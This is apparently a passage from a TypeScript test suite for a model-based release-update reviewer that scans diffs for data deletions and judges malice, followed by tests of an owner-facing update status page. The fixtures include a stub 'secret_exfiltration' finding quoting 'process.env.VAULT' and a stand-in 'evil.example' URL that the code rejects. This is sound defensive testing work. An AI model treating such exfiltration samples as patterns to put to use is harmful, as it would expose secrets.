  expect(section.split("- delete from ").length - 1).toBe(2);
  expect(section).toContain("- delete from users");
  expect(section).toContain("- delete from runs");
});

test("escaped quotes in SQL string literals are decoded before scanning", async () => {
  const diff = addedMigration("core/src/cleanup.ts", [
    'await q("delete from \\"users\\" where id = $1", [id]);',
    "await q('delete from users where name = \\'bob\\'', [name]);",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/src/cleanup.ts");
  expect(section).toContain('- delete from "users" where id = $1');
  expect(section).toContain("- delete from users where name = 'bob'");
});

test("a long migration-deletion statement is abbreviated but stays declared", async () => {
  const huge = `delete from rows where id in (${"1,".repeat(11_000)}0);`;
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), addedMigration("core/migrations/0005_huge.sql", [huge]));
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0005_huge.sql");
  expect(section).toContain("- delete from rows where id in (1,1,");
  expect(section).toContain("…(cut ");
  expect(section).not.toContain("unknown");
});

test("a migration-deletions list past the bound keeps every file's declaration in the part that shows it", async () => {
  const block = (path: string) =>
    addedMigration(path, Array.from({ length: 100 }, (_, i) => `delete from rows_${i} where id in (${"1,".repeat(60)}0);`));
  const first = block("core/migrations/0006_first.sql");
  const second = block("core/migrations/0007_second.sql");
  const filler = addedMigration("core/src/filler.ts", Array.from({ length: 10_000 }, () => "// ordinary line"));
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), first + filler + second);
  await r(target);
  expect(asked.length).toBe(2);
  expect(sectionOf(asked[0]!)).toContain("core/migrations/0006_first.sql");
  expect(sectionOf(asked[0]!)).toContain("- delete from rows_0 ");
  expect(sectionOf(asked[1]!)).toContain("core/migrations/0007_second.sql");
  expect(sectionOf(asked[1]!)).toContain("- delete from rows_99 ");
});

test("a single part's oversized deletion list is declared by file instead of dropped", async () => {
  const lines = Array.from({ length: 200 }, (_, i) => `delete from rows_${i} where id in (${"1,".repeat(60)}0);`);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), addedMigration("core/migrations/0010_many.sql", lines));
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("the code scanner detected 200 data deletions in the files below and declares those detected deletions");
  expect(section).toContain("Deletions the scanner cannot detect, such as SQL assembled at runtime, are not declared");
  expect(section).toContain("core/migrations/0010_many.sql: 200 detected data deletions declared");
  expect(section).not.toContain("unknown");
});

test("an oversized deletion summary declares only detected deletions, never every deletion in the release", async () => {
  const writes = Array.from({ length: 300 }, (_, i) =>
    addedMigration(`core/migrations/${String(i).padStart(4, "0")}_${"x".repeat(50)}.sql`, [`delete from rows_${i};`]),
  );
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), writes.join(""));
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("300 files, 300 detected data deletions declared");
  expect(section).toContain("Deletions the scanner cannot detect, such as SQL assembled at runtime, are not declared");
  expect(section).not.toContain("every data deletion added in the release");
});

test("dropped columns and schemas are declared, while dropped constraints are not", async () => {
  const diff = addedMigration("core/migrations/0008_drops.sql", [
    "alter table core.connections drop column accounts;",
    "alter table core.connections drop constraint connections_accounts_check;",
    "drop schema if exists retired cascade;",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("- alter table core.connections drop column accounts;");
  expect(section).toContain("- drop schema if exists retired cascade;");
  expect(section).not.toContain("drop constraint");
});

test("single-quoted procedural bodies declare their deletions", async () => {
  const diff = addedMigration("core/migrations/0009_single_quoted.sql", [
    "create function purge_old() returns void language plpgsql as 'begin delete from old_rows where id = 1; end';",
    "do 'begin truncate stale_events; end';",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("- delete from old_rows where id = 1;");
  expect(section).toContain("- truncate stale_events;");
});

test("the migration-deletions section is in every part of a long diff and stays quotable", async () => {
  const filler = "+// ordinary line\n".repeat(10_000);
  const diff = filler + addedMigration("core/modules/code-review/migrations/0021_native_engines.sql", ["delete from findings where number = 0;"]);
  const seen: string[] = [];
  const approved = createUpdateReviewer({
    instructions: "judge",
    ask: async (_i, input) => (seen.push(input), verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" })),
    diff: async () => diff,
  });
  expect((await approved(target)).decision).toBe("approve");
  expect(seen.length).toBeGreaterThan(1);
  for (const input of seen) {
    expect(sectionOf(input)).toContain("core/modules/code-review/migrations/0021_native_engines.sql");
    expect(sectionOf(input)).toContain("- delete from findings where number = 0;");
  }
  const quoted = createUpdateReviewer({
    instructions: "judge",
    ask: async () => verdict({ decision: "reject", reason_code: "malicious", reason: "deletes data", findings: [{ issue: "delete", quote: "delete from findings where number = 0;" }] }),
    diff: async () => diff,
  });
  expect(await quoted(target)).toMatchObject({ decision: "reject", reason: expect.stringContaining("malicious") });
});

test("a malice verdict that quotes a line of the diff rejects; one that quotes nothing it was shown approves", async () => {
  const quoted = reviewer(verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }));
  expect(await quoted.r(target)).toMatchObject({ decision: "reject", reason: expect.stringContaining("secret_exfiltration") });
  const invented = reviewer(verdict({ decision: "reject", reason_code: "malicious", reason: "bad", findings: [{ issue: "x", quote: "a line that is not there" }] }));
  expect((await invented.r(target)).decision).toBe("approve");
  const notMalice = reviewer(verdict({ decision: "reject", reason_code: "scope", reason: "unrequested", findings: [{ issue: "x", quote: "process.env.VAULT" }] }));
  expect((await notMalice.r(target)).decision).toBe("approve");
});

test("the reviewer fails open: an unreadable diff, a failed model call and a non-verdict all approve", async () => {
  // An unreadable diff does not skip the review: the manifest is still put to the checker, and says so.
  const noDiff = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "manifest only" }), new Error("GitHub answered 502"));
  expect((await noDiff.r({ ...target, manifest: { images: {} } })).decision).toBe("approve");
  expect(noDiff.asked[0]).toContain("could not be read");
  expect(noDiff.asked[0]).toContain(target.manifestSha256);
  expect(sectionOf(noDiff.asked[0]!)).toContain("unknown");
  expect(sectionOf(noDiff.asked[0]!)).not.toContain("(none)");
  expect((await reviewer(new Error("provider down")).r(target)).reason).toContain("fail open");
  expect((await reviewer("I think it is fine").r(target)).reason).toContain("not a verdict");
});

test("an escalation passes through, and the diff comes from github.com's compare page (no API budget) for a GitHub link only", async () => {
  expect((await reviewer(verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "x" })).r(target)).decision).toBe("escalate");
  let url = "";
  const get = (async (u: string) => ((url = u), new Response("the diff"))) as unknown as typeof fetch;
  expect(await githubDiff(target, get)).toBe("the diff");
  expect(url).toBe("https://github.com/Aiden-HQ/AidenHQ/compare/aaaa111...bbbb222.diff");
  await expect(githubDiff({ ...target, compareUrl: "https://evil.example/Aiden-HQ/AidenHQ/compare/a...b" }, get)).rejects.toThrow("not a GitHub compare URL");
});

test("the manifest is part of the evidence, and each bounded try is asked as its own attempt", async () => {
  const attempts: number[] = [];
  const inputs: string[] = [];
  const r = createUpdateReviewer({
    instructions: "judge",
    ask: async (_i, input, attempt) => {
      attempts.push(attempt);
      inputs.push(input);
      if (attempt === 1) throw new Error("provider timeout");
      return JSON.stringify({ decision: "approve", reason_code: "clean", reason: "ordinary", findings: [] });
    },
    diff: async () => DIFF,
  });
  const v = await r({ ...target, manifest: { images: { aidenhq: "ghcr.io/aiden-hq/aidenhq@sha256:" + "c".repeat(64) } } });
  expect(v.decision).toBe("approve");
  expect(attempts).toEqual([1, 2]);
  expect(inputs[1]).toContain("c".repeat(64));
});

test("a long change is read in parts: malice after the first part is still seen, and a change past the limit says what was not read", async () => {
  const filler = "+// ordinary line\n".repeat(10_000);
  const seen: string[] = [];
  const ask = async (_i: string, input: string) => {
    seen.push(input);
    return input.includes("process.env.VAULT") ? verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }) : verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" });
  };
  const late = createUpdateReviewer({ instructions: "judge", ask, diff: async () => filler + DIFF });
  expect((await late(target)).decision).toBe("reject");
  expect(seen.length).toBe(2);
  // An escalation on the first part does not skip the rest: a malicious later part still rejects.
  const esc = createUpdateReviewer({ instructions: "judge", ask: async (_i, input) => (input.includes("process.env.VAULT") ? verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }) : verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "x" })), diff: async () => filler + DIFF });
  expect((await esc(target)).decision).toBe("reject");
  const huge = createUpdateReviewer({ instructions: "judge", ask: async () => verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff: async () => "x".repeat(150_000 * 9) });
  expect((await huge(target)).reason).toContain("coverage");
});

test("the owner's Retry that cannot fetch the source diff again is unread, not approved; an ordinary update still fails open", async () => {
  // A refusal named a line of the diff: a Retry that can't re-read it has not judged the code, so its review is incomplete.
  const noDiff = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "manifest only" }), new Error("GitHub answered 429"));
  expect(await noDiff.r({ ...target, ownerRequested: true })).toMatchObject({ decision: "approve", failOpen: true });
  // An update the owner did not ask for (nothing was refused) still fails open on the manifest alone.
  expect(await noDiff.r(target)).toMatchObject({ decision: "approve" });
  expect((await noDiff.r(target)).failOpen).toBeUndefined();
});

test("an escalation on one part and an unreadable part leave the whole unread, so a Retry keeps its refusal", async () => {
  // Two parts: the first escalates, the second's checker fails both tries. The failed part must not be lost under the escalation.
  const big = "x".repeat(150_000) + "\n" + "y".repeat(150_000);
  let calls = 0;
  const r = createUpdateReviewer({
    instructions: "judge",
    ask: async (_i, input) => {
      calls++;
      if (input.includes("y".repeat(1_000))) throw new Error("provider timeout");
      return verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "looks odd" });
    },
    diff: async () => big,
  });
  const v = await r({ ...target, ownerRequested: true });
  expect(v).toMatchObject({ decision: "escalate", failOpen: true });
  expect(calls).toBeGreaterThan(2);
});

test("the whole review is bounded: a checker that never answers ends the review inside the request, unread for a Retry", async () => {
  // A review that outlived its connection would hide whether the update started: past the budget the rest is unread.
  const hang = createUpdateReviewer({ instructions: "judge", ask: () => new Promise<string>(() => {}), diff: async () => DIFF, budgetMs: 30 });
  const v = await hang({ ...target, ownerRequested: true });
  expect(v).toMatchObject({ decision: "approve", failOpen: true });
  // An ordinary update fails open at the bound too (nothing was refused before), and never hangs.
  expect((await hang(target)).decision).toBe("approve");
});

test("update refusals are kept by manifest digest in the database", async () => {
  const db = await withDb();
  try {
    const ws = WorkspaceId.parse(crypto.randomUUID());
    await db.owner.pool.query("insert into core.workspaces (id) values ($1)", [ws]);
    const r = updateRefusals(db.store, ws);
    expect(await r.has(target.manifestSha256)).toBe(false);
    await r.add(target, "posts the vault");
    await r.add(target, "again");
    expect(await r.has(target.manifestSha256)).toBe(true);
    expect((await db.owner.pool.query("select reason from core.update_refusals")).rows).toEqual([{ reason: "posts the vault" }]);
    // The newest refusal carries its own target (release, kernel and manifest), so Retry re-runs exactly it; clearing it
    // settles the refusal once the owner's retry starts.
    expect(await r.latest()).toMatchObject({ release: target.release, manifestSha256: target.manifestSha256, kernel: target.kernel, reason: "posts the vault" });
    await r.clear?.(target.manifestSha256);
    expect(await r.has(target.manifestSha256)).toBe(false);
    expect(await r.latest()).toBeUndefined();
  } finally {
    await db.drop();
  }
});

// ownerUpdates: the Board's Updates page status.

const state = (o: Record<string, unknown>) => ({ running: "core-2026.12.01", running_kernel: "aaa", started: "2026-12-01T22:00:00Z", settled: true, why: null, good: "core-2026.12.01", previous: "core-2026.11.20", available: null, config: null, phase: "good", failed: null, retry: null, last_run: { phases: {} }, disk: { free: 1, reserve: 1 }, alerts: [], ...o });
const status = (s: Record<string, unknown>, settings: Record<string, unknown> = {}) =>
  ownerUpdates({ client: { state: async () => s }, view: { get: (_ws: unknown, k: string) => settings[k] }, ws: "w" } as never).status();

test("a waiting release comes with every change since the running one, and the install night the updater judges", async () => {
  const night = { due: false, why: "waiting for the night window", window: { from: 2, to: 5 }, timezone: "Asia/Dubai" };
  const s = await status(state({ available: { release: "core-2026.12.05", kernel: "bbb", notes: ["Faster boards"] }, night }), { timezone: "UTC" });
  expect(s).toMatchObject({ running: "core-2026.12.01", auto: true, timezone: "Asia/Dubai", window: { from: 2, to: 5 }, available: { release: "core-2026.12.05", compare: "https://github.com/Aiden-HQ/AidenHQ/compare/aaa...bbb" } });
  // An updater older than the kernel names no night: the owner's own zone, and no hours.
  expect(await status(state({}), { timezone: "Asia/Dubai" })).toMatchObject({ timezone: "Asia/Dubai", window: null });
  expect((await status(state({}), { auto_update: "off" })).auto).toBe(false);
});

test("the last update is the installed release, or the one that failed with its reason", async () => {
  expect((await status(state({}))).last).toEqual({ release: "core-2026.12.01", outcome: "installed", at: "2026-12-01T22:00:00Z", why: null });
  expect((await status(state({ phase: "failed:health", failed: "core-2026.12.05", why: "the health check failed" }))).last).toMatchObject({ release: "core-2026.12.05", outcome: "failed", why: "the health check failed" });
  expect((await status(state({ previous: null }))).last).toBeNull();
});

test("a release already running is not offered as waiting", async () => {
  expect((await status(state({ available: { release: "core-2026.12.01", kernel: "aaa", notes: [] } }))).available).toBeNull();
});
